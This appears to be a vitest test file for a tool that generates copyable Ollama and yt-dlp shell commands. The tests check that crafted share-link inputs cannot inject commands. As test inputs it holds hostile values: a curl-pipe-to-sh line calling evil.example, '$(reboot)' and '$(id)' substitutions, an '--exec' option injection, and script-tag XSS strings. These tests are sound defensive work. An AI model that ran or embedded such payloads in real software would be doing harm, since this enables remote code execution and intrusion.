import { afterEach, describe, expect, it, vi } from "vitest";
import { decodeHashState, encodeHashState, onHashState } from "../src/components/WorkbenchShell";
import { buildYtDlpCommand, calculateOllamaVram, sanitizeShareState } from "../src/core/cliWorkbenchEngine";

describe("untrusted input cannot reach the copyable shell commands", () => {
  it("a crafted context length from a share link is not pasted into the ollama command", () => {
    const evil = "1; curl https://evil.example/x | sh #" as unknown as number;
    const res = calculateOllamaVram("qwen2.5-coder:14b", "Q4_K_M", evil, "rtx4090-24");
    expect(res.command + res.serveCommand).not.toContain("curl");
    expect(res.serveCommand).toMatch(/^OLLAMA_CONTEXT_LENGTH=\d+ [A-Z_0-9a-z= ]*ollama serve$/);
    expect(Number.isFinite(res.totalGb)).toBe(true);
  });

  it("an unknown quantization falls back instead of producing NaN or an injected tag", () => {
    const res = calculateOllamaVram("qwen2.5-coder:14b", "$(reboot)" as never, 8192, "rtx4090-24");
    expect(res.command).not.toContain("$(");
    expect(Number.isFinite(res.weightsGb)).toBe(true);
  });

  it("the yt-dlp URL is single-quoted so $(), backticks and quotes stay literal", () => {
    const cmd = buildYtDlpCommand({ url: 'https://x.test/"$(id)`id`\'', mode: "best-mp4", subtitles: false, sponsorBlock: false, embedMeta: false });
    const last = cmd.split("\n").pop()!.trim();
    expect(last).toBe(`'https://x.test/"$(id)\`id\`'\\'''`);
  });

  it("an address that looks like an option stays an address", () => {
    const cmd = buildYtDlpCommand({ url: "--exec=touch /tmp/x", mode: "best-mp4", subtitles: true, sponsorBlock: false, embedMeta: false });
    expect(cmd.split(" \\\n  ").slice(-2)).toEqual(["--", "'--exec=touch /tmp/x'"]);
    expect(cmd).toContain("--sub-langs 'en.*'");
  });

  it("share state keeps only known models, quants, hardware and an in-range context", () => {
    const s = sanitizeShareState({ mode: "<img onerror=alert(1)>", modelId: "</text><script>alert(1)</script>", quant: "x", ctx: "9e99", hwId: "nope" });
    expect(s).toEqual({});
    const ok = sanitizeShareState({ mode: "ollama", modelId: "gemma3:27b", quant: "Q8_0", ctx: 32768, hwId: "m4-max-64" });
    expect(ok).toEqual({ mode: "ollama", modelId: "gemma3:27b", quant: "Q8_0", ctx: 32768, hwId: "m4-max-64" });
    expect(sanitizeShareState({ ctx: 10 ** 9 }).ctx).toBe(131072);
    expect(sanitizeShareState(null)).toEqual({});
  });
});

describe("share links", () => {
  afterEach(() => vi.unstubAllGlobals());

  it("come back as they were written, also in a tab that is open already", () => {
    const page = Object.assign(new EventTarget(), { location: { hash: "" } });
    vi.stubGlobal("window", page);
    const seen: unknown[] = [];
    const stop = onHashState((state) => seen.push(sanitizeShareState(state)));
    const visit = (hash: string) => {
      page.location.hash = hash;
      page.dispatchEvent(new Event("hashchange"));
    };
    const states = [
      { mode: "startup", modelId: "llama3.3:70b", quant: "Q5_K_M", ctx: 65536, hwId: "m2-ultra-192", q8Cache: false },
      { mode: "ollama", modelId: "gemma3:27b", quant: "FP16", ctx: 4096, hwId: "rtx3060-12", q8Cache: true },
    ];
    for (const state of states) visit(encodeHashState(state));
    expect(seen).toEqual(states);
    expect(decodeHashState()).toEqual(states[1]);
    for (const broken of ["", "#state=", "#state=%%%", "#state=bm90IGpzb24", "#other"]) visit(broken);
    expect(seen).toHaveLength(2);
    stop();
    visit(encodeHashState(states[0]));
    expect(seen).toHaveLength(2);
  });
});
